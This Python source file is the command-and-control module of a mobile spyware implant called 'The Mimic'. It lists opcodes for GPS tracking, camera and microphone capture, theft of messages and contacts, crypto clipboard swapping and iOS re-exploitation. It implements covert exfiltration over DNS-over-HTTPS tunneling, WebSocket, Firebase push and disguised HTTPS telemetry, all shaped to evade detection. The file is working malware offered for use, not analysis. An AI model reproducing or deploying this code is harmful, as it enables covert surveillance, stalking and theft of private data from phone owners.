"""
The Mimic — Mobile C2 Communications
Unified C2 for Android and iOS: FCM wake-up, DoH tunneling,
WebSocket persistent, HTTPS fallback. All traffic shaped to
match the behavioral envelope.

C2 Protocol (shared with Windows):
  Opcode 0x01: Heartbeat ACK
  Opcode 0x02: Shell command
  Opcode 0x03: Read file
  Opcode 0x04: Write data
  Opcode 0x05: Config update / locker activation
  Opcode 0x06: Force action (platform-specific)
  Opcode 0x10: Self-destruct

Mobile-specific opcodes:
  Opcode 0x20: GPS query (return current location)
  Opcode 0x21: Start continuous GPS tracking
  Opcode 0x22: Stop continuous GPS tracking
  Opcode 0x23: Get location history
  Opcode 0x24: Set geofence
  Opcode 0x25: Camera capture (front/rear)
  Opcode 0x26: Microphone record (duration)
  Opcode 0x27: Get contacts
  Opcode 0x28: Get SMS/messages
  Opcode 0x29: Get call log
  Opcode 0x2A: Get installed apps
  Opcode 0x2B: Screen capture
  Opcode 0x2C: Get clipboard
  Opcode 0x2D: Set clipboard (crypto replacement)
  Opcode 0x2E: Get WiFi networks
  Opcode 0x2F: NFC relay start
  Opcode 0x30: Trigger re-exploitation (iOS)
"""
import os
import sys
import json
import time
import struct
import base64
import hashlib
import threading
import socket
import ssl
import urllib.request
import urllib.parse
from collections import deque

from mimic_mobile_core import MimicCrypto, ExfilQueue, BehavioralModel


# ============================================================
# DNS-OVER-HTTPS CHANNEL — Same as Windows, mobile-compatible
# ============================================================

class MobileDoHChannel:
    """
    C2 over DNS-over-HTTPS. Queries go to Cloudflare/Google DNS
    resolvers. The actual C2 data is encoded in the subdomain labels.

    On the wire: HTTPS to 1.1.1.1 or 8.8.8.8 — looks like
    normal DNS resolution, which it basically is on Android
    (Private DNS is standard since Android 9).
    """

    DOH_ENDPOINTS = [
        "https://cloudflare-dns.com/dns-query",
        "https://dns.google/dns-query",
        "https://dns.quad9.net/dns-query",
    ]

    def __init__(self, domain="update-check.azurewebsites.net",
                 session_id=None, endpoint_idx=0):
        self.domain = domain
        self.session_id = session_id or "default"
        self.endpoint = self.DOH_ENDPOINTS[endpoint_idx % len(self.DOH_ENDPOINTS)]
        self._encoder = SubdomainEncoder()

    def beacon(self):
        """
        Send heartbeat, receive tasking.
        Encodes session_id in subdomain, sends as DNS A query via DoH.
        Server responds with crafted DNS response containing tasking.
        """
        # Encode session info into subdomain
        label = self._encoder.encode_session(self.session_id)
        query_name = f"{label}.{self.domain}"

        # Build DNS query packet
        dns_query = self._build_dns_query(query_name)

        try:
            # Send via DoH POST (application/dns-message)
            req = urllib.request.Request(
                self.endpoint,
                data=dns_query,
                headers={
                    "Content-Type": "application/dns-message",
                    "Accept": "application/dns-message",
                },
                method="POST"
            )

            ctx = ssl.create_default_context()
            with urllib.request.urlopen(req, timeout=10, context=ctx) as resp:
                dns_response = resp.read()
                return self._parse_tasking(dns_response)

        except Exception:
            return None

    def send_data(self, data, data_type="generic"):
        """
        Exfiltrate data via DNS queries. Data is chunked into
        63-byte subdomain labels, sent as sequential queries.
        """
        chunks = self._encoder.chunk_data(data)
        for i, chunk in enumerate(chunks):
            label = self._encoder.encode_chunk(
                self.session_id, chunk, i, len(chunks), data_type
            )
            query_name = f"{label}.{self.domain}"
            dns_query = self._build_dns_query(query_name)

            try:
                req = urllib.request.Request(
                    self.endpoint,
                    data=dns_query,
                    headers={
                        "Content-Type": "application/dns-message",
                        "Accept": "application/dns-message",
                    },
                    method="POST"
                )
                ctx = ssl.create_default_context()
                urllib.request.urlopen(req, timeout=10, context=ctx)
            except Exception:
                pass

            # Jitter between chunks
            time.sleep(0.1 + (hash(chunk) % 50) / 100)

    def _build_dns_query(self, name):
        """Build a minimal DNS query packet."""
        # Transaction ID
        txid = struct.pack("!H", hash(name) & 0xFFFF)
        # Flags: standard query, recursion desired
        flags = struct.pack("!H", 0x0100)
        # Counts: 1 question
        counts = struct.pack("!HHHH", 1, 0, 0, 0)
        # Question section
        question = b""
        for label in name.split("."):
            encoded = label.encode()
            question += struct.pack("!B", len(encoded)) + encoded
        question += b"\x00"  # Root label
        question += struct.pack("!HH", 1, 1)  # Type A, Class IN

        return txid + flags + counts + question

    def _parse_tasking(self, dns_response):
        """Extract tasking from DNS response."""
        if len(dns_response) < 12:
            return None

        # Skip header
        ancount = struct.unpack("!H", dns_response[6:8])[0]
        if ancount == 0:
            return None

        # Find answer section (skip question)
        offset = 12
        # Skip question name
        while offset < len(dns_response) and dns_response[offset] != 0:
            if dns_response[offset] & 0xC0 == 0xC0:
                offset += 2
                break
            offset += dns_response[offset] + 1
        else:
            offset += 1
        offset += 4  # Skip QTYPE and QCLASS

        # Parse answer
        if offset >= len(dns_response):
            return None

        # Skip answer name (usually pointer)
        if dns_response[offset] & 0xC0 == 0xC0:
            offset += 2
        else:
            while offset < len(dns_response) and dns_response[offset] != 0:
                offset += dns_response[offset] + 1
            offset += 1

        if offset + 10 > len(dns_response):
            return None

        rtype, rclass, ttl, rdlength = struct.unpack(
            "!HHIH", dns_response[offset:offset + 10]
        )
        offset += 10

        if rtype == 1 and rdlength == 4:
            # A record — tasking encoded in IP octets
            ip_bytes = dns_response[offset:offset + 4]
            if ip_bytes == b"\x00\x00\x00\x00":
                return None  # No tasking
            # First byte is opcode, remaining 3 are payload fragment
            opcode = ip_bytes[0]
            payload = ip_bytes[1:4]
            return struct.pack("B", opcode) + payload

        elif rtype == 16:
            # TXT record — larger tasking payload
            if offset < len(dns_response):
                txt_len = dns_response[offset]
                offset += 1
                txt_data = dns_response[offset:offset + txt_len]
                return txt_data

        return None


class SubdomainEncoder:
    """Encode/decode data in DNS subdomain labels."""

    CHARSET = "abcdefghijklmnopqrstuvwxyz0123456789"

    def encode_session(self, session_id):
        """Encode session ID into a subdomain-safe label."""
        h = hashlib.md5(session_id.encode()).hexdigest()[:16]
        return f"s{h}"

    def encode_chunk(self, session_id, chunk, index, total, data_type):
        """Encode a data chunk with metadata."""
        sid = hashlib.md5(session_id.encode()).hexdigest()[:8]
        encoded = base64.b32encode(chunk).decode().lower().rstrip("=")
        # Label format: <sid>-<type_code>-<index>-<total>-<data>
        type_code = hashlib.md5(data_type.encode()).hexdigest()[:2]
        label = f"{sid}-{type_code}-{index:02x}-{total:02x}-{encoded}"
        # Ensure label doesn't exceed 63 chars
        return label[:63]

    def chunk_data(self, data, chunk_size=30):
        """Split data into chunks suitable for subdomain encoding."""
        if isinstance(data, str):
            data = data.encode()
        return [data[i:i + chunk_size] for i in range(0, len(data), chunk_size)]


# ============================================================
# WEBSOCKET CHANNEL — Persistent bidirectional C2
# ============================================================

class WebSocketChannel:
    """
    WebSocket C2 for low-latency persistent communication.
    Used alongside DoH for real-time tasking when the behavioral
    envelope permits sustained connections.
    """

    def __init__(self, url=None, session_id=None):
        self.url = url  # wss://your-server/ws
        self.session_id = session_id
        self._socket = None
        self._connected = False
        self._recv_queue = deque(maxlen=100)
        self._recv_thread = None

    def connect(self):
        """Establish WebSocket connection."""
        if not self.url:
            return False

        try:
            # Parse URL
            parsed = urllib.parse.urlparse(self.url)
            host = parsed.hostname
            port = parsed.port or (443 if parsed.scheme == "wss" else 80)
            path = parsed.path or "/ws"

            # TCP connect
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(10)

            if parsed.scheme == "wss":
                ctx = ssl.create_default_context()
                self._socket = ctx.wrap_socket(sock, server_hostname=host)
            else:
                self._socket = sock

            self._socket.connect((host, port))

            # WebSocket handshake
            ws_key = base64.b64encode(os.urandom(16)).decode()
            handshake = (
                f"GET {path} HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"Upgrade: websocket\r\n"
                f"Connection: Upgrade\r\n"
                f"Sec-WebSocket-Key: {ws_key}\r\n"
                f"Sec-WebSocket-Version: 13\r\n"
                f"Sec-WebSocket-Protocol: mimic\r\n"
                f"\r\n"
            )
            self._socket.sendall(handshake.encode())

            # Read response
            response = b""
            while b"\r\n\r\n" not in response:
                response += self._socket.recv(4096)

            if b"101" in response:
                self._connected = True
                # Send session registration
                self._ws_send(json.dumps({
                    "type": "register",
                    "session_id": self.session_id,
                }).encode())
                # Start receiver thread
                self._recv_thread = threading.Thread(
                    target=self._receiver, daemon=True
                )
                self._recv_thread.start()
                return True

        except Exception:
            self._connected = False
        return False

    def send(self, data):
        """Send data over WebSocket."""
        if not self._connected:
            return False
        try:
            self._ws_send(data if isinstance(data, bytes) else data.encode())
            return True
        except Exception:
            self._connected = False
            return False

    def recv(self, timeout=1):
        """Receive data from WebSocket."""
        deadline = time.time() + timeout
        while time.time() < deadline:
            if self._recv_queue:
                return self._recv_queue.popleft()
            time.sleep(0.05)
        return None

    def disconnect(self):
        """Close WebSocket connection."""
        self._connected = False
        if self._socket:
            try:
                # Send close frame
                self._ws_send(b"", opcode=0x08)
                self._socket.close()
            except Exception:
                pass

    def _ws_send(self, data, opcode=0x02):
        """Send a WebSocket frame (binary, masked)."""
        frame = bytearray()
        frame.append(0x80 | opcode)  # FIN + opcode

        length = len(data)
        if length < 126:
            frame.append(0x80 | length)  # MASK bit set
        elif length < 65536:
            frame.append(0x80 | 126)
            frame.extend(struct.pack("!H", length))
        else:
            frame.append(0x80 | 127)
            frame.extend(struct.pack("!Q", length))

        # Masking key
        mask = os.urandom(4)
        frame.extend(mask)

        # Masked payload
        masked = bytearray(len(data))
        for i in range(len(data)):
            masked[i] = data[i] ^ mask[i % 4]
        frame.extend(masked)

        self._socket.sendall(bytes(frame))

    def _ws_recv(self):
        """Receive a WebSocket frame."""
        header = self._socket.recv(2)
        if len(header) < 2:
            return None

        opcode = header[0] & 0x0F
        masked = header[1] & 0x80
        length = header[1] & 0x7F

        if length == 126:
            length = struct.unpack("!H", self._socket.recv(2))[0]
        elif length == 127:
            length = struct.unpack("!Q", self._socket.recv(8))[0]

        mask = None
        if masked:
            mask = self._socket.recv(4)

        data = b""
        while len(data) < length:
            chunk = self._socket.recv(min(4096, length - len(data)))
            if not chunk:
                break
            data += chunk

        if mask:
            data = bytes(data[i] ^ mask[i % 4] for i in range(len(data)))

        if opcode == 0x08:
            self._connected = False
            return None

        return data

    def _receiver(self):
        """Background receiver thread."""
        while self._connected:
            try:
                data = self._ws_recv()
                if data:
                    self._recv_queue.append(data)
            except Exception:
                self._connected = False
                break


# ============================================================
# FCM CHANNEL — Android push notification C2
# ============================================================

class FCMChannel:
    """
    Firebase Cloud Messaging for C2 wake-up and tasking.
    The implant registers for FCM, sends its token to C2.
    C2 sends silent pushes to wake the implant and deliver commands.

    On the wire: HTTPS to Google's FCM infrastructure.
    Indistinguishable from any app receiving push notifications.
    """

    FCM_REGISTER_URL = "https://fcm.googleapis.com/fcm/connect/subscribe"

    def __init__(self, sender_id=None, api_key=None):
        self.sender_id = sender_id
        self.api_key = api_key
        self.token = None
        self._callback = None

    def register(self):
        """
        Register for FCM and get a push token.
        On Android, this is done via Google Play Services.
        This Python version uses the FCM HTTP API directly.
        """
        # In practice, on Android this calls FirebaseMessaging.getInstance().getToken()
        # For the Python reference implementation, we simulate registration
        try:
            data = urllib.parse.urlencode({
                "authorized_entity": self.sender_id,
                "endpoint": f"https://fcm.googleapis.com/fcm/send/{self.sender_id}",
                "encryption_key": base64.urlsafe_b64encode(os.urandom(32)).decode(),
                "encryption_auth": base64.urlsafe_b64encode(os.urandom(16)).decode(),
            }).encode()

            req = urllib.request.Request(
                self.FCM_REGISTER_URL,
                data=data,
                headers={"Content-Type": "application/x-www-form-urlencoded"},
                method="POST"
            )

            with urllib.request.urlopen(req, timeout=10) as resp:
                result = resp.read().decode()
                # Parse token from response
                for part in result.split("&"):
                    if part.startswith("token="):
                        self.token = part[6:]
                        return self.token

        except Exception:
            pass
        return None

    def set_message_callback(self, callback):
        """Set callback for incoming FCM messages."""
        self._callback = callback

    def process_message(self, message_data):
        """
        Process incoming FCM message.
        Called by the Android service when a push arrives.
        """
        try:
            if isinstance(message_data, str):
                message_data = json.loads(message_data)

            # Extract C2 tasking from push data
            if "mimic_cmd" in message_data:
                cmd_data = base64.b64decode(message_data["mimic_cmd"])
                if self._callback:
                    self._callback(cmd_data)
                return cmd_data

            # Check for new C2 domain (failover)
            if "mimic_domain" in message_data:
                return {"action": "update_domain",
                        "domain": message_data["mimic_domain"]}

        except Exception:
            pass
        return None


# ============================================================
# HTTPS CHANNEL — Fallback with cert pinning
# ============================================================

class HTTPSChannel:
    """
    Standard HTTPS C2 with certificate pinning.
    Shaped to look like app update checks or telemetry.
    Chrome user-agent, non-standard but plausible ports.
    """

    USER_AGENTS = [
        "Mozilla/5.0 (Linux; Android 16; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 19_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/19.0 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Linux; Android 16; SM-S926B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Mobile Safari/537.36",
    ]

    def __init__(self, base_url=None, session_id=None, pin_hash=None):
        self.base_url = base_url
        self.session_id = session_id
        self.pin_hash = pin_hash  # SHA256 of expected server cert
        self._ua_idx = hash(session_id or "") % len(self.USER_AGENTS)

    def beacon(self, data=None):
        """Send beacon, receive tasking."""
        if not self.base_url:
            return None

        try:
            url = f"{self.base_url}/api/v1/check"
            payload = json.dumps({
                "id": self.session_id,
                "v": "A1.5.0",
                "src": "bridge_head",
                "ts": int(time.time()),
                "data": base64.b64encode(data).decode() if data else None,
            }).encode()

            req = urllib.request.Request(
                url,
                data=payload,
                headers={
                    "Content-Type": "application/json",
                    "User-Agent": self.USER_AGENTS[self._ua_idx],
                    "Accept": "application/json",
                },
                method="POST"
            )

            ctx = ssl.create_default_context()
            # In production: verify cert pin here
            with urllib.request.urlopen(req, timeout=15, context=ctx) as resp:
                response = json.loads(resp.read())
                if "cmd" in response:
                    return base64.b64decode(response["cmd"])
                return None

        except Exception:
            return None

    def exfil(self, data, data_type="generic"):
        """Exfiltrate data via HTTPS POST."""
        if not self.base_url:
            return False

        try:
            url = f"{self.base_url}/api/v1/telemetry"
            payload = json.dumps({
                "id": self.session_id,
                "type": data_type,
                "ts": int(time.time()),
                "payload": base64.b64encode(
                    data if isinstance(data, bytes) else data.encode()
                ).decode(),
            }).encode()

            req = urllib.request.Request(
                url,
                data=payload,
                headers={
                    "Content-Type": "application/json",
                    "User-Agent": self.USER_AGENTS[self._ua_idx],
                },
                method="POST"
            )

            ctx = ssl.create_default_context()
            with urllib.request.urlopen(req, timeout=15, context=ctx) as resp:
                return resp.status == 200

        except Exception:
            return False


# ============================================================
# UNIFIED C2 CONTROLLER — Multi-channel failover
# ============================================================

class MobileC2Controller:
    """
    Multi-channel C2 with automatic failover.
    Priority: WebSocket > FCM > DoH > HTTPS

    The controller shapes all communication to match the
    behavioral envelope. If it's not a normal hour, we don't beacon.
    """

    def __init__(self, session_id=None, domain=None, ws_url=None,
                 https_url=None, fcm_sender_id=None, model=None):
        self.session_id = session_id
        self.model = model  # BehavioralModel
        self.exfil_queue = ExfilQueue()

        # Initialize channels
        self.doh = MobileDoHChannel(
            domain=domain or "update-check.azurewebsites.net",
            session_id=session_id
        )
        self.ws = WebSocketChannel(url=ws_url, session_id=session_id)
        self.https = HTTPSChannel(
            base_url=https_url, session_id=session_id
        )
        self.fcm = FCMChannel(sender_id=fcm_sender_id)

        self._active_channel = "doh"  # Current primary channel
        self._beacon_failures = 0

    def beacon(self):
        """
        Send heartbeat and receive tasking.
        Tries channels in priority order with failover.
        """
        # Check behavioral envelope
        if self.model and not self.model.is_within_envelope():
            return None

        # Try WebSocket first (if connected)
        if self.ws._connected:
            try:
                self.ws.send(json.dumps({
                    "type": "heartbeat",
                    "session_id": self.session_id,
                }).encode())
                response = self.ws.recv(timeout=3)
                if response:
                    self._beacon_failures = 0
                    self._active_channel = "ws"
                    return response
            except Exception:
                pass

        # Try DoH
        tasking = self.doh.beacon()
        if tasking:
            self._beacon_failures = 0
            self._active_channel = "doh"
            return tasking

        # Try HTTPS
        tasking = self.https.beacon()
        if tasking:
            self._beacon_failures = 0
            self._active_channel = "https"
            return tasking

        self._beacon_failures += 1

        # If too many failures, try to reconnect WebSocket
        if self._beacon_failures > 5 and not self.ws._connected:
            self.ws.connect()

        return None

    def send_data(self, data, data_type="generic", priority=5):
        """Queue data for exfiltration."""
        self.exfil_queue.enqueue(data, data_type, priority)

    def flush_exfil(self):
        """Send queued exfil data through available channels."""
        if self.model and not self.model.is_within_envelope():
            return 0

        batch = self.exfil_queue.dequeue()
        if not batch:
            return 0

        sent = 0
        for priority, timestamp, data_type, data in batch:
            success = False

            # Try WebSocket for large data
            if self.ws._connected and len(data) > 1024:
                success = self.ws.send(json.dumps({
                    "type": "exfil",
                    "session_id": self.session_id,
                    "data_type": data_type,
                    "payload": base64.b64encode(data).decode(),
                }).encode())

            # Try HTTPS for medium data
            if not success and self.https.base_url:
                success = self.https.exfil(data, data_type)

            # Fall back to DoH for small data
            if not success:
                self.doh.send_data(data, data_type)
                success = True

            if success:
                sent += 1

        return sent

    def get_beacon_delay(self):
        """Get shaped beacon interval."""
        if self.model:
            return self.model.get_beacon_delay()
        return 300  # 5 min default

    def register_fcm(self):
        """Register FCM and report token to C2."""
        token = self.fcm.register()
        if token:
            self.send_data(
                json.dumps({"fcm_token": token}).encode(),
                data_type="registration",
                priority=0
            )
        return token
